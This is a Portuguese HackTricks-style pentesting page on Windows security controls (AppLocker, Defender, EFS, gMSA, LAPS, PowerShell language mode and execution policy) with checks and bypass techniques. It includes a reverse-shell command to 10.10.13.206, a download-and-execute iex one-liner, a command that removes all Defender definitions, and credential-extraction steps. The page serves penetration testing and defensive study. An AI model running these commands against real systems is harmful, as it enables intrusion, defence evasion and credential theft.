# <span class="translation-source-anchor" id="windows-security-controls"></span>Controles de segurança do Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Política do AppLocker

Uma lista de permissões de aplicativos é uma relação de aplicativos de software ou executáveis aprovados que podem estar presentes e ser executados em um sistema. O objetivo é proteger o ambiente contra malware nocivo e software não aprovado que não atenda às necessidades específicas de negócios de uma organização.

O [AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) é a **solução da Microsoft para lista de permissões de aplicativos** e dá aos administradores de sistema controle sobre **quais aplicativos e arquivos os usuários podem executar**. Ele oferece **controle granular** sobre executáveis, scripts, arquivos do Windows Installer, DLLs, aplicativos empacotados e instaladores de aplicativos empacotados.\
É comum que as organizações **bloqueiem cmd.exe e PowerShell.exe** e o acesso de gravação a determinados diretórios, **mas tudo isso pode ser contornado**.

### <span class="translation-source-anchor" id="check"></span>Verificação

Verifique quais arquivos/extensões estão na lista de bloqueio/permissão:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` avalia arquivos candidatos para uma identidade específica com base em uma política do AppLocker. Teste a conta cujo token executará a carga útil, pois as regras podem se aplicar a usuários ou grupos; `Get-AppLockerFileInformation` também é útil para inspecionar o caminho, o hash e os metadados do editor que podem corresponder às regras.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Antes de considerar um resultado de teste negado como um bloqueio efetivo, inspecione o **modo de aplicação efetivo dessa coleção de regras** e o serviço Identidade do Aplicativo. `AuditOnly` avalia as regras, mas ainda permite a execução, enquanto `NotConfigured` não equivale a desativado quando essa coleção contém regras.<sup>[[7]](#references)</sup> Um serviço `AppIDSvc` parado impede a aplicação do AppLocker.<sup>[[9]](#references)</sup> Essas verificações diferenciam um contorno real de uma política que nunca bloqueou o arquivo.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Para um teste de execução controlado, compare o log de eventos do AppLocker: **8003/8006** indicam que o EXE/DLL ou script/MSI teria sido bloqueado no modo de auditoria; **8004/8007** indicam que ele foi realmente bloqueado. Teste o mesmo tipo de arquivo e a mesma identidade do caminho de execução pretendido.<sup>[[8]](#references)</sup>

Este caminho do Registro contém as configurações e políticas aplicadas pelo AppLocker, permitindo revisar o conjunto atual de regras aplicadas no sistema:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Contorno

- **Pastas graváveis** úteis para contornar a política do AppLocker: se o AppLocker permitir a execução de qualquer conteúdo em `C:\Windows\System32` ou `C:\Windows`, há **pastas graváveis** que você pode usar para **contorná-la**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Binários [**"LOLBAS"**](https://lolbas-project.github.io/) comumente **confiáveis** também podem ser úteis para contornar o AppLocker.
- **Regras mal elaboradas também podem ser contornadas**
  - Por exemplo, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, você pode criar uma **pasta chamada `allowed`** em qualquer lugar, e ela será permitida.
  - As organizações também costumam se concentrar em **bloquear o executável `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, mas se esquecem dos **outros** [**locais dos executáveis do PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), como `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ou `PowerShell_ISE.exe`.
- A **aplicação de regras a DLLs raramente é habilitada** , devido à carga adicional que pode impor ao sistema e à quantidade de testes necessários para garantir que nada deixe de funcionar. Portanto, usar **DLLs como backdoors ajudará a contornar o AppLocker**.
- Você pode usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **executar código do PowerShell** em qualquer processo e contornar o AppLocker. Para mais informações, consulte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Armazenamento de credenciais

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gerenciador de Contas de Segurança (SAM)

As credenciais locais estão neste arquivo; as senhas estão em formato de hash.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autoridade de Segurança Local (LSA) - LSASS

As **credenciais** (em formato de hash) são **armazenadas** na **memória** deste subsistema por motivos de logon único (SSO).\
A **LSA** administra a **política de segurança** local (política de senhas, permissões de usuários...), a **autenticação**, os **tokens de acesso**...\
A LSA é responsável por **verificar** as credenciais fornecidas no arquivo **SAM** (para um logon local) e **comunicar-se** com o **controlador de domínio** para autenticar um usuário do domínio.

As **credenciais** são **armazenadas** no **processo LSASS**: tíquetes Kerberos, hashes NT e LM e senhas facilmente descriptografadas.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Segredos da LSA

A LSA pode armazenar algumas credenciais no disco:

- Senha da conta de computador do Active Directory (controlador de domínio inacessível).
- Senhas das contas de serviços do Windows
- Senhas de tarefas agendadas
- Outras (senhas de aplicativos IIS...)

### NTDS.dit

É o banco de dados do Active Directory. Está presente somente em controladores de domínio.

## Defender

O [**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) é um antivírus disponível no Windows 10 e no Windows 11, além de várias versões do Windows Server. Ele **bloqueia** ferramentas comuns de pentest, como **`WinPEAS`**. No entanto, há maneiras de **contornar essas proteções**.

### <span class="translation-source-anchor" id="check-1"></span>Verificação

Para verificar o **status** do **Defender** , você pode executar o cmdlet do PowerShell **`Get-MpComputerStatus`** (verifique o valor de **`RealTimeProtectionEnabled`** para saber se a proteção está ativa):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Para enumerá-lo, você também pode executar:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Sistema de Arquivos Criptografados (EFS)

O EFS protege arquivos por meio de criptografia, usando uma **chave simétrica** conhecida como **Chave de Criptografia de Arquivo (FEK)**. Essa chave é criptografada com a **chave pública** do usuário e armazenada nos metadados NTFS `$EFS` do arquivo (`$LOGGED_UTILITY_STREAM`), **não** em um fluxo de dados alternativo `$DATA` comum.<sup>[[10]](#references)</sup> Quando a descriptografia é necessária, a **chave privada** correspondente do certificado digital do usuário desembrulha a FEK. Um agente de recuperação de dados (DRA) configurado possui uma cópia criptografada separada da FEK no Campo de Recuperação de Dados.<sup>[[13]](#references)</sup>

**Cenários de descriptografia sem iniciativa do usuário** incluem:

- Quando arquivos ou pastas são movidos para um sistema de arquivos sem EFS, como [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), eles são descriptografados automaticamente.
- Arquivos criptografados enviados pela rede via protocolo SMB/CIFS são descriptografados antes da transmissão.

Esse método de criptografia permite **acesso transparente** aos arquivos criptografados pelo proprietário. No entanto, simplesmente alterar a senha do proprietário e iniciar sessão não permitirá a descriptografia.

**Principais conclusões**:

- O EFS usa uma FEK simétrica, criptografada com a chave pública do usuário.
- A descriptografia usa a chave privada do usuário para acessar a FEK.
- A descriptografia automática ocorre em condições específicas, como ao copiar para FAT32 ou durante a transmissão pela rede.
- Os arquivos criptografados ficam acessíveis ao proprietário sem etapas adicionais.

### <span class="translation-source-anchor" id="check-efs-info"></span>Verificar informações do EFS

Não deduza o uso do EFS com base em `%APPDATA%\Microsoft\Protect`: esse local armazena chaves mestras DPAPI usadas por muitos recursos do Windows.<sup>[[19]](#references)</sup> Em vez disso, inspecione um arquivo criptografado com `cipher /c "C:\path\file"` para listar os certificados do usuário e de recuperação. `cipher /e` e `cipher /d` criptografam e descriptografam arquivos para uma entidade que possui a chave privada correspondente.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Descriptografar arquivos EFS

Se `cipher /c` listar um certificado de recuperação e você tiver sua **chave privada DRA correspondente** em um PFX, importe esse PFX no repositório de certificados do usuário atual, e então descriptografe o arquivo.<sup>[[11]](#references)[[12]](#references)</sup> Um certificado DRA recém-gerado não pode descriptografar arquivos antigos: sua chave pública já deve ter sido incluída quando o arquivo foi criptografado. O acesso por ACL do NTFS ou apenas redefinir a senha da conta não fornece a chave privada necessária.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Tornando-se a autoridade do sistema

Essa abordagem exige que o **usuário vítima** esteja **executando** um **processo** no host. Nesse caso, a partir de uma sessão `meterpreter`, você pode personificar o token do processo do usuário (`impersonate_token` de `incognito`). Como alternativa, você pode `migrate` para o processo do usuário.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Descobrir a senha do usuário

O Mimikatz pode importar o certificado e a chave privada do usuário e, em seguida, usá-los para descriptografar arquivos protegidos por EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Contas de serviço gerenciadas de grupo (gMSA)

A Microsoft desenvolveu as **Contas de serviço gerenciadas de grupo (gMSA)** para simplificar o gerenciamento de contas de serviço em infraestruturas de TI. Ao contrário das contas de serviço tradicionais, que geralmente têm a configuração "**A senha nunca expira**" ativada, as gMSAs oferecem uma solução mais segura e fácil de gerenciar:

- **Gerenciamento automático de senhas**: as gMSAs usam uma senha complexa de 240 bytes, que normalmente é alterada a cada 30 dias. Os controladores de domínio a derivam usando o material de chave KDS, eliminando a necessidade de atualizações manuais de senha.<sup>[[16]](#references)[[20]](#references)</sup>
- **Segurança aprimorada**: essas contas não podem ser bloqueadas e não podem ser usadas para logons interativos, o que aumenta sua segurança.
- **Suporte a vários hosts**: as gMSAs podem ser compartilhadas entre vários hosts, o que as torna ideais para serviços executados em vários servidores.
- **Suporte a tarefas agendadas**: ao contrário das contas de serviço gerenciadas, as gMSAs permitem executar tarefas agendadas.
- **Gerenciamento simplificado de SPN**: o sistema atualiza automaticamente o Nome da Entidade de Serviço (SPN) quando há alterações nos detalhes sAMaccount ou no nome DNS do computador, simplificando o gerenciamento de SPNs.

Um controlador de domínio constrói o atributo LDAP _**msDS-ManagedPassword**_ no momento da leitura, usando material de senha derivado do KDS; o valor não é uma senha armazenada de forma independente. Ela normalmente muda a cada 30 dias.<sup>[[20]](#references)</sup> O [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) retornado **não é uma senha criptografada**: seu campo `CurrentPassword` contém a senha em texto não criptografado.<sup>[[14]](#references)</sup> O acesso é verificado com base em `msDS-GroupMSAMembership`; portanto, qualquer entidade de segurança com direitos de recuperação está incluída, não apenas administradores ou hosts de serviço.<sup>[[15]](#references)</sup> A conexão LDAP deve garantir a confidencialidade, por exemplo, por meio de LDAPS ou encapsulamento SASL.<sup>[[20]](#references)</sup>

Para derivar senhas offline após a exposição da chave raiz do KDS, consulte [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Você pode ler essa senha com o [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Encontre mais informações nesta publicação**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Confira também esta [página da web](https://cube0x0.github.io/Relaying-for-gMSA/) sobre como realizar um **ataque de retransmissão NTLM** para **ler** a **senha** da **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Durante a enumeração, diferencie o **Microsoft LAPS legado** da implementação nativa do **Windows LAPS** . O Windows LAPS foi lançado nas atualizações do Windows de 11 de abril de 2023 e pode fazer backup de uma senha gerenciada de administrador local no **Active Directory do Windows Server** ou no **Microsoft Entra ID**. Em implantações integradas ao AD, ele também pode criptografar senhas, manter um histórico de senhas criptografadas e gerenciar a senha DSRM de um controlador de domínio. O MSI legado para download está obsoleto nas versões mais recentes do Windows, embora o Windows LAPS possa operar no modo de emulação legado.<sup>[[6]](#references)</sup>

Como o Microsoft LAPS legado e o Windows LAPS são implementações distintas, identifique qual deles está implantado antes de aplicar ataques específicos a atributos ou cmdlets. A página vinculada aborda descoberta, enumeração de ACLs, recuperação, manipulação de expiração e recuperação offline sem duplicar esses procedimentos aqui.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Modo de linguagem restrita do PowerShell

O [**Modo de linguagem restrita**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) do PowerShell **bloqueia muitos dos recursos** necessários para usar o PowerShell com eficiência, como objetos COM, permitindo apenas tipos .NET aprovados, fluxos de trabalho baseados em XAML, classes do PowerShell e muito mais.

### <span class="translation-source-anchor" id="check-2"></span>**Verificar**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Contornar

`powershell.exe -Version 2` era um método legado de downgrade, disponível apenas em hosts com o mecanismo opcional do PowerShell 2 instalado. Ele não está mais incluído no Windows 11 24H2 nem no Windows Server 2025 atualizados; não o considere um método atual de contornar o CLM.<sup>[[17]](#references)</sup> Sob controle de aplicativos, o PowerShell executa código não confiável em Linguagem Restrita, enquanto scripts confiáveis pela política podem ser executados em Linguagem Completa.<sup>[[18]](#references)</sup>

Em configurações mais antigas, você pode usar [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Para compilá-lo, talvez seja necessário** **** _**Adicionar uma Referência**_ -> _Procurar_ ->_Procurar_ -> adicionar `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` e **alterar o projeto para .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Contorno direto:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell reverso:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Você pode usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **executar código do PowerShell** em qualquer processo e contornar o modo restrito. Para mais informações, consulte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Política de execução do PowerShell

Por padrão, ela é definida como **restrita.** Principais maneiras de contornar essa política:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Mais informações podem ser encontradas [aqui](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interface do Provedor de Suporte de Segurança (SSPI)

É a API que pode ser usada para autenticar usuários.

A SSPI será responsável por encontrar o protocolo adequado para duas máquinas que desejam se comunicar. O método preferencial para isso é o Kerberos. Em seguida, a SSPI negociará qual protocolo de autenticação será usado; esses protocolos de autenticação são chamados de Provedores de Suporte de Segurança (SSP), estão localizados em cada máquina Windows na forma de uma DLL e ambas as máquinas devem oferecer suporte ao mesmo protocolo para que possam se comunicar.

### <span class="translation-source-anchor" id="main-ssps"></span>Principais SSPs

- **Kerberos**: o preferido
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** e **NTLMv2**: motivos de compatibilidade
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: servidores Web e LDAP, senha na forma de hash MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL e TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: usado para negociar o protocolo a ser utilizado (Kerberos ou NTLM, sendo Kerberos o padrão)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>A negociação pode oferecer vários métodos ou apenas um.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — Controle de Conta de Usuário

[O Controle de Conta de Usuário (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) é um recurso que permite **solicitações de consentimento para atividades com privilégios elevados**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Como contornar o AppLocker e o modo de linguagem restrita do PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Como descriptografar arquivos EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Retransmissão para gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 maneiras de contornar a política de execução do PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Usar os cmdlets do Windows PowerShell do AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Visão geral do Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Trabalhar com regras do AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Usar o Visualizador de Eventos com o AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Processos e interações do AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Fluxos de arquivo (sistemas de arquivos locais)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Comando Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Comando Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Fazer backup da chave privada do agente de recuperação EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Atributo ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Contas de serviço gerenciadas de grupo seguras](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Recursos removidos do Windows para clientes](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Use o App Control para proteger o PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Evento 4693 e chaves mestras do DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Criação de msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
